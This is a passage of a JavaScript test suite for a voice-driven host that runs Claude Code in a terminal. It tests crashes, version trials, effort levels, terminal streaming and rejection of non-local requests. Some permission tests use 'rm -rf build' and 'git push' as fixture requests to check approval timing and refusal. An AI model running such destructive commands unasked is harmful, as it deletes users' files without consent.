  await until('the next task', () => w.claude.turn?.text === 'the next')
  w.claude.finish('ok')
  await w.idle('the next task')
  await until('the command to end', () => w.claude.background.length === 0 && w.claude.stray.length === 0)
  same([w.view.state, w.finished.length], ['idle', 1])
})
await test('a command in the background counts as work until it ends, and is named', async () => {
  const w = await worker()
  await w.busy()
  await w.claude.tool('Bash', { command: 'npm run watch', run_in_background: true })
  w.claude.finish('started it')
  await until('the report', () => w.finished.length === 1)
  same([w.view.state, w.view.activity, w.log('done')], ['working', 'In the background: npm run watch', ['Finished this part, more is running']])
  w.claude.background = []
  await w.claude.take('<task-notification>\n<task-id>bg0</task-id>\n</task-notification>', 'task-notification')
  w.claude.finish('it ended')
  await w.idle('the command')
  same(w.finished.length, 2)
})

console.log('== 5. another model ==')
await test('the terminal is ended and the session goes on in a new one, with the draft; /model is never typed', async () => {
  const w = await worker({ answer: done, boxMs: 15 })
  w.send('one')
  await w.idle('the first task')
  const [first] = w.claudes
  first.box = 'half a thought'
  w.model = 'opus'
  w.send('two')
  await until('another terminal', () => w.claudes.length === 2)
  assert(first.over, 'two at once')
  await w.idle('the second task')
  await w.claude.quiet()
  same([w.claude.resumed, w.claude.option('--model'), w.claude.ran, w.claude.box], [first.session, 'opus', ['two'], 'half a thought'])
  assert(![...first.writes, ...w.claude.writes].join('').includes('/model'))
  same(w.view.sessionId, first.session)
})
await test('while work runs the choice waits', async () => {
  const w = await worker()
  await w.busy()
  w.model = 'opus'
  w.send('two')
  await until('it to be queued', () => w.claude.queue.length === 1)
  same(w.claudes.length, 1)
})

console.log('== 6. the terminal ends, or never comes ==')
await test('a crash in the middle of the work is told, and the next task goes on in a new terminal', async () => {
  const w = await worker([{}, { answer: done }])
  await w.busy()
  w.claude.permission('rm -rf build')
  await until('the request', () => w.asks.length === 1)
  w.claude.end(139)
  await until('the news', () => w.news.length > 0)
  same([w.news[0].kind, w.news[0].tasks, w.view.state, w.closed.length], ['failed', ['the work'], 'failed', 1])
  assert(/exit code 139/.test(w.news[0].text), w.news[0].text)
  w.send('the next')
  await w.idle('the next task')
  same([w.claudes.length, w.claude.resumed, w.claude.ran], [2, w.claudes[0].session, ['the next']])
})
await test('the user closes it at rest: no alarm', async () => {
  const w = await worker({ answer: done })
  w.send('one')
  await w.idle('the task')
  w.claude.end(0)
  await until('the log', () => w.log('done').includes('Claude Code was closed in the terminal'))
  same([w.log('error'), w.view.state, w.news.length], [[], 'idle', 1])
})
await test('one that keeps ending is given up, and what is left to do goes to the other worker', async () => {
  const w = await worker({ isDeaf: true })
  w.send('the task')
  for (let count = 1; count <= 3; count += 1) {
    await until(`terminal ${count}`, () => w.claudes.length === count && w.claude.isReady)
    await sleep(5)
    w.claude.end(1)
  }
  await until('it to be given up', () => w.failures.length > 0)
  same([left(w), w.failures[0].isNewVersion, w.claudes.length], [[{ text: 'the task', effort: '' }], false, 3])
  assert(/keeps ending/.test(w.failures[0].reason))
})
await test('one that says nothing is told of, and then given up', async () => {
  const w = await worker({ isMute: true }, { isReady: false, timings: { startMs: 40 } })
  await until('the notice', () => w.notices.length > 0)
  assert(/not started yet/.test(w.notices[0]) && /look at the terminal/.test(w.notices[0]), w.notices[0])
  await until('it to be given up', () => w.failures.length > 0)
  await w.failures[0].closed
  same([w.failures[0].isNewVersion, w.claude.over], [false, true])
})
await test('one that stops answering is given up after a while, and does not hang', async () => {
  const w = await worker({}, { timings: { contactMs: 200, commandMs: 30 } })
  await w.busy()
  await sleep(300)
  same(w.news, [], 'as long as it answers it is there')
  w.claude.how.isDeaf = true
  await until('the news', () => w.news.length > 0)
  same([w.news[0].kind, w.news[0].tasks], ['failed', ['the work']])
  assert(/stopped answering/.test(w.news[0].text) && w.claudes[0].over)
})
await test('a PC that has slept does not cost the terminal: it is asked before it is given up', async () => {
  const w = await worker({ answer: done }, { timings: { contactMs: 200, commandMs: 30 } })
  const { now } = Date
  try {
    for (const hours of [1, 9]) {
      Date.now = () => now() + hours * 3_600_000
      await sleep(300)
      same([w.claudes.length, w.claude.over, w.news, w.log('error')], [1, false, [], []], `after ${hours} h`)
    }
    w.send('the task')
    await until('the task', () => w.claude.ran.includes('the task'))
    // One that is not there after all is still given up.
    await w.idle('the task')
    w.claude.how.isDeaf = true
    Date.now = () => now() + 20 * 3_600_000
    await until('it to be given up', () => w.claudes[0].over)
  } finally {
    Date.now = now
  }
})
await test('another version of Claude Code is not used: it has to be tried out first', async () => {
  const w = await worker({ version: '10.0.0' }, { isReady: false })
  w.send('the task')
  await until('it to be given up', () => w.failures.length > 0)
  same([w.failures[0].isNewVersion, left(w), w.claude.writes], [true, [{ text: 'the task', effort: '' }], []])
})

console.log('== 7. the whole talk ==')
/** Where the fakes' trial leaves what it makes. */
const trialFolder = place.trial.folder
/** A Claude Code that does what the trial asks of it. */
const triable = (extra = {}) => ({
  version: '2.1.356', ...extra,
  answer: (text, claude) => {
    if (!text.startsWith('Run this one shell command')) return 'ready'
    claude.onFill = (next) => {
      claude.onFill = undefined
      assert(next !== '')
      setImmediate(() => { claude.permission(/(?:touch|mkdir) \S+/.exec(text)[0]) })
    }
    return undefined
  },
  onRun: (command, claude) => {
    const [, name] = /^(?:touch|mkdir) (made-\w+)$/.exec(command) ?? []
    if (name === undefined) return
    if (isWsl) writeFileSync(join(trialFolder, name), '')
    else mkdirSync(join(trialFolder, name))
    setTimeout(() => { if (claude.turn !== undefined) claude.finish('done') }, 5)
  },
})
let stages = 0
/**
 * `voice-agent.ts` and `terminal.ts`, over fakes. `hows` are the Claude
 * Codes in the order they are started, the last for all that follow. The first
 * is the trial's unless `passed` names a version that has passed before. `claudeCode`
 * is what {@link rig} calls `claude`, and `start` the body of the request that starts voice.
 */
const stage = async (hows, { passed, config = {}, installed = '2.1.356', hasTerminals = true, claudeCode = {}, start = {} } = {}) => {
  stages += 1
  const trialPath = join(temp, `trial${stages}`, 'terminal-check.json')
  const self = { claudes: [], cleaned: [], asked: 0, trialPath, installed }
  const list = Array.isArray(hows) ? hows : [hows]
  const spawnOther = (spec) => {
    const { argv } = spec
    if (asksVersion(spec)) { self.asked += 1; return over(`${self.installed} (Claude Code)\n`) }
    if (argv.some(arg => arg.startsWith('for f in ~/.claude/projects/'))) { self.cleaned.push(argv.at(-1)); return over('') }
    if (!isChannel(spec)) return undefined
    const claude = new ResumingClaude(list[Math.min(self.claudes.length, list.length - 1)])
    self.claudes.push(claude)
    return claude.handle
  }
  const disposers = []
  const routes = new Map()
  if (hasTerminals) terminalPart.apply({
    logger: { info: () => {}, warn: () => {}, error: () => {} },
    effect: (factory) => { disposers.push(factory()) },
    webServer: { register: (route) => { routes.set(route.path, route); return () => {} } },
  }, new terminalPart.Config({}), {
    spawn: (file, args, options) => {
      const claude = self.claudes.find(({ dir }) => isWsl ? args.at(-1) === `. ${dir}/launch.sh` : args.includes(inSpool(dir, 'mod')))
      return Object.assign(claude, { options }).pty(file, args, options.env)
    },
  })
  if (passed !== undefined) {
    mkdirSync(join(trialPath, '..'), { recursive: true })
    writeFileSync(trialPath, JSON.stringify({ version: passed, mod: modVersion(place), isPassed: true, at: '2020-12-22T00:00:00.000Z' }))
  }
  const { terminal: timings, ...rest } = config
  const r = await rig({ workerView: 'terminal', terminal: { ...TIMINGS, trialMs: 3000, trialPath, ...timings }, ...rest }, spawnOther, { ...claudeCode, onForget: (id) => { self.cleaned.push(id) } })
  for (const [path, route] of routes) r.routes.set(path, route)
  const { session } = (await r.post('/voice-agent/start', start)).json()
  const events = await r.listen(session)
  Object.assign(self, r, {
    session, events, front: r.kind('front')[0],
    result: () => JSON.parse(readFileSync(trialPath, 'utf8')),
    say: async text => { await r.post('/voice-agent/say', { session, text }, playedAll(events)) },
    sessions: async () => (await r.send('GET', '/terminal/sessions')).json().sessions,
    /** What the front model was told, by its beginning. */
    told: part => self.front.users.map(content).filter(text => text.includes(part)),
    /** What the host has announced by itself. */
    announced: part => events.said().filter(text => text.startsWith('Claude Code wants to ') && text.includes(part)),
    dispose: async () => {
      await r.dispose()
      for (const disposer of disposers.splice(0).reverse()) await disposer()
    },
  })
  Object.defineProperties(self, {
    claude: { get: () => self.claudes.at(-1) },
    view: { get: () => last(events.of('worker')) },
    prints: { get: () => r.kind('worker') },
  })
  // Answer whatever the front model is told, so that the next thing can be.
  self.front.reply('Hello.')
  const { onMessage } = self.front
  self.front.onMessage = (message) => {
    onMessage(message)
    if (message.type !== 'user') return
    const isAsked = self.next !== undefined && content(message).includes('please')
    const reply = isAsked ? `On it. <task${self.attributes}>${self.next}</task>` : 'All right.'
    if (isAsked) self.next = undefined
    setImmediate(() => { self.front.reply(reply) })
  }
  self.task = async (task, attributes = '') => {
    self.next = task
    self.attributes = attributes
    await self.say('please start that')
  }
  stagesOpen.add(self)
  return self
}
const stagesOpen = new Set()
const act = (label, fn) => check(label, async () => {
  try {
    await fn()
  } finally {
    for (const opened of stagesOpen) await opened.dispose()
    stagesOpen.clear()
  }
})
const inTerminal = s => until('the terminal', () => s.view?.terminal !== undefined && s.claude?.isReady && s.view)

await act('print serves at once; the trial passes beside it, is written down, and the terminal goes on with the same session', async () => {
  const s = await stage([triable(), { version: '2.1.356', answer: done }])
  await s.task('the first task')
  const print = await until('the print worker', () => s.prints.find(({ users }) => users.length > 0))
  same(s.view.terminal, undefined)
  await until('the trial', () => existsSync(s.trialPath), 4000)
  await sleep(50)
  same(s.claudes.length, 1, 'the terminal waits for the work')
  print.finish('the first is done')
  await inTerminal(s)
  same([s.claudes.length, s.claude.resumed, print.exited], [2, 'sess-1', true])
  const { version, mod, isPassed, reason } = s.result()
  same([version, mod, isPassed, reason], ['2.1.356', modVersion(place), true, undefined])
  const [trial] = s.claudes
  same([trial.over, s.cleaned, trial.option('--model'), trial.option('--setting-sources')], [true, [trial.session], 'haiku', 'project,local'])
  assert(!existsSync(join(trialFolder, `made-${trial.session.slice(0, 8)}`)), 'a file is left')
  assert(s.logs.some(line => line.endsWith('Claude Code 2.1.356 works in a terminal')), s.logs.join('\n'))
  assert(trial.decisions.every(({ by }) => by === 'hook'))
  await s.task('the second task')
  await until('the second', () => s.claude.ran.includes('the second task'))
  await until('its news', () => s.told('done').length > 0)
})
await act('a version that takes no tool from the mod passes as well, and the log says so', async () => {
  const s = await stage([triable({ hasNoTools: true }), { version: '2.1.356', hasNoTools: true }])
  await inTerminal(s)
  assert(s.logs.some(line => line.includes('works in a terminal, but took no tool')), s.logs.join('\n'))
  same(s.claude.notes, [WORKER_NOTE])
})
await act('only the settings this session needs are given, and the mod; nothing is written to the user\'s', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  await inTerminal(s)
  same(JSON.parse(s.claude.files.get('settings.json')), { ...NOTE_SETTINGS, tui: 'fullscreen', disableAgentView: true })
  same([s.claude.option('--settings'), s.claude.option('--plugin-dir')], [inSpool(s.claude.dir, 'settings.json'), inSpool(s.claude.dir, 'mod')])
  assert(![...s.claude.files.keys()].some(name => name.includes('..') || name.startsWith('/')), 'a file outside the folder')
})
await act('a version that has passed is not tried again; another one is', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  await inTerminal(s)
  same([s.claudes.length, s.cleaned], [1, []])
  await s.dispose()
  const t = await stage([triable(), { version: '2.1.356' }], { passed: '2.1.355' })
  await until('the trial', () => t.result().version === '2.1.356', 4000)
  await inTerminal(t)
  same(t.claudes.length, 2)
})
for (const [what, how, why] of [
  ['Enter approves although there is text', { isUnsafe: true }, /Enter answered a request/],
  ['the box takes text under a dialog', { isOpen: true }, /took text into the prompt box while a request was open/],
  ['the box takes keys under a dialog', { isShared: true }, /took a key while a request was open/],
  ['the mod does not answer', { isDeaf: true }, /task did not reach it/],
  ['the note does not reach Claude', { hasNoGreeting: true }, /did not take the note/],
]) {
  await act(`a version where ${what} is not used: the log stays, and the user is told why`, async () => {
    const s = await stage(triable(how))
    await until('the result', () => existsSync(s.trialPath), 5000)
    await until('the news', () => s.told('live terminal is not available').length > 0)
    assert(why.test(s.result().reason) && s.result().isPassed === false, JSON.stringify(s.result()))
    assert(why.test(s.told('live terminal is not available')[0]), 'the reason is not told')
    await s.task('the task')
    await until('the print worker', () => s.prints.some(({ users }) => users.length > 0))
    same([s.claudes.length, s.view.terminal, s.claude.over, s.cleaned.length], [1, undefined, true, 1])
  })
}
await act('no version, or no `terminal.ts`: the log, and why', async () => {
  const s = await stage(triable(), { installed: 'command not found' })
  await until('the news', () => s.told('did not say which version').length > 0)
  same(s.claudes.length, 0)
  await s.dispose()
  const t = await stage(triable(), { hasTerminals: false })
  await until('the news', () => t.told('terminals are not available').length > 0)
  same([t.view?.terminal, t.claude.over], [undefined, true])
})
await act('`workerView: log` starts no terminal and no trial', async () => {
  const s = await stage(triable(), { config: { workerView: 'log' } })
  await s.task('the task')
  await until('the print worker', () => s.prints.some(({ users }) => users.length > 0))
  same([s.asked, s.claudes.length], [0, 0])
})
await act('a permission: too early a yes decides nothing, a later one does, and so does the button', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356', config: { approvalMinDelayMs: 300 } })
  await inTerminal(s)
  await s.task('the work')
  await until('the turn', () => s.claude.turn !== undefined && s.claude.commands.at(-1)?.op === 'restore')
  s.claude.permission('rm -rf build')
  await until('the announcement', () => s.announced('rm dash rf build').length > 0)
  await sleep(30)
  await s.say('yes')
  await until('it to be announced once more', () => s.announced('rm dash rf build').length === 2)
  same(s.claude.decisions, [], 'the early yes')
  await sleep(350)
  await s.say('yes')
  await until('the approval', () => s.claude.decisions.length === 1)
  const id = s.claude.permission('git push')
  await until('the second', () => s.events.of('ask').length === 2)
  same((await s.post('/voice-agent/answer', { session: s.session, askId: id, allow: false })).status, 200)
  await until('the refusal', () => s.claude.decisions.length === 2)
  same((await s.post('/voice-agent/answer', { session: s.session, askId: id, allow: true })).status, 409)
  same(s.claude.decisions.map(({ isAllowed, by }) => [isAllowed, by]), [[true, 'hook'], [false, 'hook']])
})
await act('what the user types on the page is a task of theirs, and its end is spoken', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  const { terminal } = await inTerminal(s)
  same((await s.post('/terminal/input', { session: terminal.id, data: 'fix it' })).status, 200)
  await s.post('/terminal/input', { session: terminal.id, data: ENTER })
  await until('the task', () => s.claude.turn?.text === 'fix it')
  await until('the log', () => s.events.of('worker-log').some(({ kind, text }) => kind === 'task' && text === 'fix it'))
  const before = s.front.users.length
  s.claude.finish('fixed the bug')
  await until('the report', () => s.told('fixed the bug').length > 0)
  assert(s.front.users.length > before)
  await s.say('how is it going')
  await until('the front model to know whose task it was', () => s.told('The user typed this to the worker').some(text => text.includes('fix it')))
})
await act('a held task is shown and told', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  await inTerminal(s)
  s.claude.offer = true
  await s.task('the task')
  await until('the view', () => s.view.held !== undefined)
  same(s.view.held, { reason: HOLD_TEXT.keyboard })
  await until('the news', () => s.told('is waiting').length > 0)
  s.claude.offer = false
  await until('the task', () => s.claude.ran.includes('the task'))
  await until('the view again', () => s.view.held === undefined)
})
await act('one that crashes again and again gives way to the print worker, which does the task', async () => {
  const s = await stage({ version: '2.1.356', isDeaf: true }, { passed: '2.1.356' })
  await inTerminal(s)
  await s.task('the task')
  await until('the task to wait', () => s.view.held !== undefined || s.view.state === 'working')
  for (let count = 1; count <= 3; count += 1) {
    await until(`terminal ${count}`, () => s.claudes.length === count && s.claude.isReady)
    await sleep(5)
    s.claude.end(1)
  }
  await until('the print worker', () => s.prints.some(({ users }) => users.some(message => content(message).includes('the task'))))
  await until('the news', () => s.told('off until voice is started again').length > 0)
  same(s.view.terminal, undefined)
})
await act('Claude Code that updated itself in between is tried out before it is used', async () => {
  const s = await stage([{ version: '2.1.356', answer: done }, { version: '2.1.357' }, triable({ version: '2.1.357' }), { version: '2.1.357', answer: done }], { passed: '2.1.356' })
  await inTerminal(s)
  await s.task('one')
  await until('the task', () => s.claude.ran.includes('one') && s.view.state === 'idle')
  s.installed = '2.1.357'
  s.claude.end(0)
  await until('the end', () => s.view.terminal === undefined)
  await s.task('two')
  await until('the print worker to do it', () => s.prints.some(({ users, exited }) => !exited && users.some(message => content(message).includes('two'))))
  s.prints.at(-1).finish('two is done')
  await until('the trial', () => s.result().version === '2.1.357', 4000)
  await until('the terminal', () => s.claudes.length === 4 && s.view.terminal !== undefined)
  same(s.claude.writes, [])
})
await act('a page that attaches past the kept output gets the modes first and a drawing', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  const { terminal } = await inTerminal(s)
  const attach = (id, isEnough) => new Promise((resolve, reject) => {
    const req = httpRequest({ host: '127.0.0.1', port: s.port, path: `/terminal/stream?session=${id}`, agent: false }, (res) => {
      let text = ''
      res.setEncoding('utf8')
      res.on('data', (chunk) => { text += chunk; if (isEnough(text)) { req.destroy(); resolve(text) } })
    })
    req.on('error', (error) => { if (!req.destroyed) reject(error) })
    req.end()
  })
  const firstData = text => JSON.parse(/^data: (.+)$/m.exec(text)[1])
  const flood = `${'x'.repeat(1023)}\n`.repeat(700)
  same((await s.post('/terminal/resize', { session: terminal.id, rows: 40, cols: 120 })).status, 200)
  s.claude.sizes.length = 0
  s.claude.print(flood)
  const replayed = JSON.stringify(firstData(await attach(terminal.id, text => /^data: .+\n\n/m.test(text))))
  assert(replayed.slice(0, 200).includes('[?1049h') && replayed.slice(0, 200).includes('[?2004h'), replayed.slice(0, 200))
  await until('the drawing', () => s.claude.sizes.length === 2)
  same(s.claude.sizes, [[119, 40], [120, 40]])
})
await act('the terminal goes on with no page, idle or at work, is the same one after a refresh, and ends with the server', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  const { terminal } = await inTerminal(s)
  const { claude } = s
  const again = async () => {
    const { session, resumed } = (await s.post('/voice-agent/start', { resume: true, session: s.session })).json()
    const events = await s.listen(session)
    await until('the state', () => events.of('worker').length > 0)
    same([resumed, events.of('worker')[0].terminal], [true, terminal])
    return { session, events }
  }
  s.events.close()
  await until('the page to be gone', () => s.events.closed)
  // Its output goes on being read, far over what is kept of it.
  for (let count = 0; count < 3; count += 1) claude.print(`${'x'.repeat(1023)}\n`.repeat(700))
  await sleep(400)
  same([s.claudes.length, claude.over], [1, false], 'idle')
  const page = await again()
  same((await s.post('/voice-agent/worker/send', { session: page.session, text: 'the work' })).status, 200)
  await until('the turn', () => claude.turn?.text === 'the work' && claude.commands.at(-1)?.op === 'restore')
  page.events.close()
  await until('that page to be gone', () => page.events.closed)
  await sleep(100)
  same([claude.over, claude.turn?.text], [false, 'the work'], 'at work')
  claude.finish('the work is done')
  await sleep(100)
  same(s.told('the work is done'), [], 'told to nobody')
  await again()
  await until('the report', () => s.told('the work is done').length === 1)
  same([s.claudes.length, claude.over, (await s.sessions()).map(({ id }) => id)], [1, false, [terminal.id]])
  await s.dispose()
  same([claude.over, claude.stdin.writableEnded], [true, true])
})
await act('nothing of the terminal answers a request that did not come from this PC', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  const { terminal } = await inTerminal(s)
  await s.claude.quiet()
  const before = [s.claude.writes.length, s.claude.sizes.length]
  for (const headers of [{ host: 'pc.example' }, { 'x-forwarded-for': '100.1.2.3' }, { via: '1.1 pc.example' }, { 'sec-fetch-site': 'cross-site' }]) {
    for (const [method, path, body] of [
      ['GET', '/terminal/sessions'], ['GET', `/terminal/stream?session=${terminal.id}`],
      ['POST', '/terminal/input', { session: terminal.id, data: ENTER }], ['POST', '/terminal/resize', { session: terminal.id, rows: 10, cols: 10 }],
    ]) same((await s.send(method, path, { headers, body: body && JSON.stringify(body) })).status, 403, `${method} ${path} with ${JSON.stringify(headers)}`)
  }
  same([s.claude.writes.length, s.claude.sizes.length, s.claude.over], [...before, false])
})
await act('the end of voice ends the terminal and the channel and empties the table, also in the middle of the work', async () => {
  const s = await stage({ version: '2.1.356' }, { passed: '2.1.356' })
  await inTerminal(s)
  await s.task('the work')
  await until('the turn', () => s.claude.turn !== undefined)
  same((await s.post('/voice-agent/stop', { session: s.session })).status, 200)
  await until('the end', () => s.claude.over)
  same([s.claude.stdin.writableEnded, await s.sessions(), s.claudes.length], [true, [], 1])
})
await act('the end of voice during a trial ends that too, and writes no result', async () => {
  const s = await stage(triable({ isMute: true }))
  await until('the trial', () => s.claudes.length === 1 && s.claude.args !== undefined)
  await s.post('/voice-agent/stop', { session: s.session })
  await until('the end', () => s.claude.over)
  await until('the cleaning', () => s.cleaned.length === 1)
  same([await s.sessions(), existsSync(s.trialPath)], [[], false])
})

console.log('== 8. small parts ==')
await check('the modes are followed across cut sequences, and a drawing that was under way holds nothing back', () => {
  const tracker = new ModeTracker()
  for (const char of '\u001b[?1049h\u001b[?25l\u001b[?1000;1006h text \u001b[?2026h') tracker.push(char)
  tracker.push('\u001b[?25h\u001b[?10')
  same(tracker.preamble(), '\u001b[?1049h\u001b[?25h\u001b[?1000h\u001b[?1006h\u001b[?10')
  const copy = tracker.copy()
  copy.push('49l')
  same([copy.isAlternateScreen, tracker.isAlternateScreen], [false, true])
})
await check('mouse movement and answers of the terminal are told from what the user does', () => {
  const kinds = data => splitInput(data).parts.map(({ kind }) => kind)
  same(kinds('\u001b[<35;1;1M\u001b[?1;2c\u001b[I\u001b[8;40;120t'), ['report', 'report', 'report', 'report'])
  same(kinds('a\u001b[<0;1;1M\u001b[A\u001b[<64;1;1M\r'), ['key', 'pointer', 'key', 'pointer', 'key'])
  same(splitInput('ab\u001b[<35;1').rest, '\u001b[<35;1')
})

console.log('== 9. the effort of a task ==')
/** The effort one request of Claude's, or of an agent's, is sent with; `own` is what it would be without the mod. */
const step = async (claude, { agentId, own = 'high' } = {}) => {
  let sent
  const stream = claude.fire('turn.step', { turnId: claude.turn?.id, agentId, effort: own }, async function* (e) {
    sent = e.effort
    yield { kind: 'text', text: 'hm' }
    return { usage: { model: 'claude-opus-5-6' } }
  })
  for await (const _ of stream) { /* The reader of the stream is what drives the hook. */ }
  return sent
}
/** Give a task with an effort, and wait for its turn. */
const begin = async (w, task, effort) => {
  w.send(task, effort)
  await until(`the turn of ${task}`, () => w.claude.turn?.text === task && w.claude.box === '' && w.claude.commands.at(-1)?.op === 'restore')
  await sleep(15)
}
const typedByHost = w => w.claudes.flatMap(claude => claude.writes).join('')
await test('every request of the task has its effort, the view shows it, and nothing is typed or restarted for it', async () => {
  const w = await worker()
  await begin(w, 'one', 'xhigh')
  same(w.view.effort, 'xhigh')
  same([await step(w.claude), await step(w.claude)], ['xhigh', 'xhigh'])
  w.claude.finish('done')
  await w.idle('the task')
  same([w.view.effort, w.view.state], [undefined, 'idle'])
  await begin(w, 'two', 'medium')
  same([await step(w.claude), w.view.effort, w.claudes.length], ['medium', 'medium', 1])
  same(typedByHost(w).replaceAll(F12, '').replaceAll(ENTER, ''), '')
  same(op(w.claude, 'load').map(({ text, effort }) => [text, effort]), [['one', 'xhigh'], ['two', 'medium']])
})
await test('a task without one runs at the session\'s own level, also after one that had one; the view names it once it is known', async () => {
  const w = await worker()
  await begin(w, 'one', 'medium')
  w.claude.finish('done')
  await w.idle('the task')
  await begin(w, 'two')
  same(w.view.effort, undefined)
  same(await step(w.claude, { own: 'high' }), 'high')
  await until('the view', () => w.view.effort === 'high')
})
await test('what the user types themselves runs at their own level; what they add to a running task does not change it', async () => {
  const w = await worker()
  await begin(w, 'one', 'xhigh')
  w.claude.user('faster')
  w.claude.user(ENTER)
  await until('it to be queued', () => w.claude.queue.length === 1)
  same(await step(w.claude), 'xhigh')
  w.claude.queue = []
  w.claude.finish('done')
  await w.idle('the task')
  w.claude.user('my own')
  w.claude.user(ENTER)
  await until('the turn', () => w.claude.turn?.text === 'my own')
  same(await step(w.claude, { own: 'high' }), 'high')
  await until('the view', () => w.view.effort === 'high')
  same(w.typed, ['faster', 'my own'])
})
await test('an agent works at the effort of the task, unless it has one of its own or nothing is known of it', async () => {
  const w = await worker()
  await begin(w, 'one', 'medium')
  await step(w.claude, { own: 'high' })
  w.claude.agents = [{ id: 'plain', status: 'running' }, { id: 'fixed', status: 'running', effort: 'high' }, { id: 'other', status: 'running', effort: 'xhigh' }]
  same(await step(w.claude, { agentId: 'plain', own: 'high' }), 'medium')
  same(await step(w.claude, { agentId: 'fixed', own: 'high' }), 'high')
  same(await step(w.claude, { agentId: 'other', own: 'xhigh' }), 'xhigh')
  same(await step(w.claude, { agentId: 'unknown', own: 'high' }), 'high')
  same(w.view.effort, 'medium', 'the view shows that of Claude itself')
})
await test('a model that takes no effort is given none', async () => {
  const w = await worker()
  await begin(w, 'one', 'medium')
  let sent = {}
  for await (const _ of w.claude.fire('turn.step', { turnId: w.claude.turn.id }, async function* (e) { sent = e; return {} })) { /* As above. */ }
  same('effort' in sent, false)
})
await test('another effort does not wait: every task goes in at once and in order, and the effort is only ever raised', async () => {
  const w = await worker()
  await begin(w, 'one', 'medium')
  const jobs = ['joins', 'a correction', 'two', 'three', 'four']
  for (const [at, job] of jobs.entries()) w.send(job, ['medium', '', 'xhigh', 'medium', ''][at])
  await until('all of them', () => w.claude.queue.length === 5 && op(w.claude, 'restore').length === 6)
  same([w.claude.queue, w.view.held, w.notices, w.claudes.length], [jobs, undefined, [], 1])
  same(op(w.claude, 'load').map(({ effort }) => effort), ['medium', 'medium', 'medium', 'xhigh', 'xhigh', 'xhigh'])
  same(await step(w.claude), 'xhigh')
  await until('the view', () => w.view.task === 'four' && w.view.effort === 'xhigh')
})
await test('the report on a request from before the effort was raised does not lower it again', async () => {
  // A task that asked for high once went on at medium for this.
  const w = await worker()
  await begin(w, 'one', 'medium')
  let letGo
  const under = (async () => {
    for await (const _ of w.claude.fire('turn.step', { turnId: w.claude.turn.id, effort: 'high' }, async function* () {
      await new Promise((resolve) => { letGo = resolve })
      yield { kind: 'text', text: 'hm' }
      return { usage: { model: 'claude-opus-5-6' } }
    })) { /* As above. */ }
  })()
  await until('the request', () => letGo !== undefined)
  w.send('two', 'high')
  await until('the second', () => w.claude.queue.length === 1 && w.claude.box === '')
  letGo()
  await under
  await until('the report', () => w.view.effort === 'medium')
  w.send('a correction')
  await until('the correction', () => w.claude.queue.length === 2)
  same([op(w.claude, 'load').at(-1).effort, await step(w.claude)], ['high', 'high'])
})
await test('after a rest the effort is that of the next task, also while a command runs in the background; while an agent runs it stays', async () => {
  const w = await worker({ isBusyWithAgents: true })
  await begin(w, 'one', 'xhigh')
  await w.claude.tool('Bash', { command: 'npm run watch', run_in_background: true })
  w.claude.finish('It runs.')
  await until('the report', () => w.finished.length === 1)
  assert(w.worker.busy, 'the command still runs')
  await begin(w, 'two', 'high')
  same(await step(w.claude, { own: 'medium' }), 'high')
  await w.claude.agent('a1', 'look')
  w.claude.finish('waiting')
  await sleep(100)
  await begin(w, 'three', 'medium')
  same(await step(w.claude, { own: 'medium' }), 'high', 'the agent goes on at what its task asked for')
})
await test('a task the mod has to hand over takes its effort along; one that is refused leaves the effort as it was', async () => {
  const w = await worker()
  w.claude.box = 'see [Pasted text #1 +40 lines]'
  w.send('one', 'xhigh')
  await until('the turn', () => w.claude.turn?.text === 'one')
  same([op(w.claude, 'submit').map(({ effort }) => effort), await step(w.claude)], [['xhigh'], 'xhigh'])
  w.claude.isStopped = true
  w.claude.finish('done')
  await until('rest', () => w.view.state === 'idle')
  w.send('two', 'medium')
  await until('the refusal', () => w.held !== undefined)
  await w.claude.take('<task-notification>x</task-notification>', 'task-notification')
  same(await step(w.claude), 'xhigh')
  w.worker.stop()
})
await test('a stop withdraws what has not been delivered, and what is given after it runs at its own effort', async () => {
  const w = await worker()
  await begin(w, 'one', 'medium')
  w.claude.offer = true
  w.send('two', 'xhigh')
  w.send('three')
  await until('the wait', () => w.held === HOLD_TEXT.keyboard)
  same(w.record.brief().map(({ text, state }) => [text, state]), [['one', 'working'], ['two', 'waiting'], ['three', 'waiting']])
  w.worker.stop()
  await until('the end', () => !w.worker.busy, 4000)
  same([w.logs.filter(({ text }) => text === 'Withdrawn').map(({ detail }) => detail), w.view.held], [['two', 'three'], undefined])
  same(w.record.brief().map(({ text, state }) => [text, state]), [['one', 'stopped'], ['two', 'withdrawn'], ['three', 'withdrawn']])
  w.claude.offer = false
  await sleep(TIMINGS.retryMs * 5)
  same(w.claude.ran, ['one'])
  await begin(w, 'four', 'high')
  same(await step(w.claude, { own: 'medium' }), 'high')
})
await test('when the terminal ends, the tasks it did not get go on in the next one with their efforts, or go to the other worker', async () => {
  const w = await worker()
  await begin(w, 'one', 'medium')
  w.claude.offer = true
  w.send('two', 'xhigh')
  w.send('three', 'high')
  await until('the wait', () => w.held !== undefined)
  w.claude.end(1)
  await until('the next terminal', () => w.claudes.length === 2 && w.claude.turn?.text === 'two' && w.claude.queue.includes('three'))
  same(await step(w.claude), 'xhigh')
  same(w.record.brief().map(({ number, state }) => [number, state === 'waiting']), [[1, false], [2, false], [3, false]])
  w.claude.end(1)
  await until('the third', () => w.claudes.length === 2 && w.news.filter(({ kind }) => kind === 'failed').length === 2)
  w.send('four', 'xhigh')
  await until('the third terminal', () => w.claudes.length === 3 && w.claude.turn?.text === 'four')
  w.claude.offer = true
  w.send('five', 'medium')
  await until('the wait', () => w.held !== undefined)
  w.claude.end(1)
  await until('it to be given up', () => w.failures.length > 0)
  same(left(w), [{ text: 'five', effort: 'medium' }])
})
await test('a fixed level is what the next task goes in at, and at rest it holds for typed ones as well', async () => {
  const w = await worker()
  await begin(w, 'one', 'medium')
  w.effort = 'max'
  w.send('a correction')
  await until('it to join', () => w.claude.queue.length === 1)
  same(await step(w.claude), 'medium')
  w.send('two', 'medium')
  await until('the next', () => w.claude.queue.length === 2)
  same(await step(w.claude), 'max')
  w.claude.queue = []
  w.claude.finish('done')
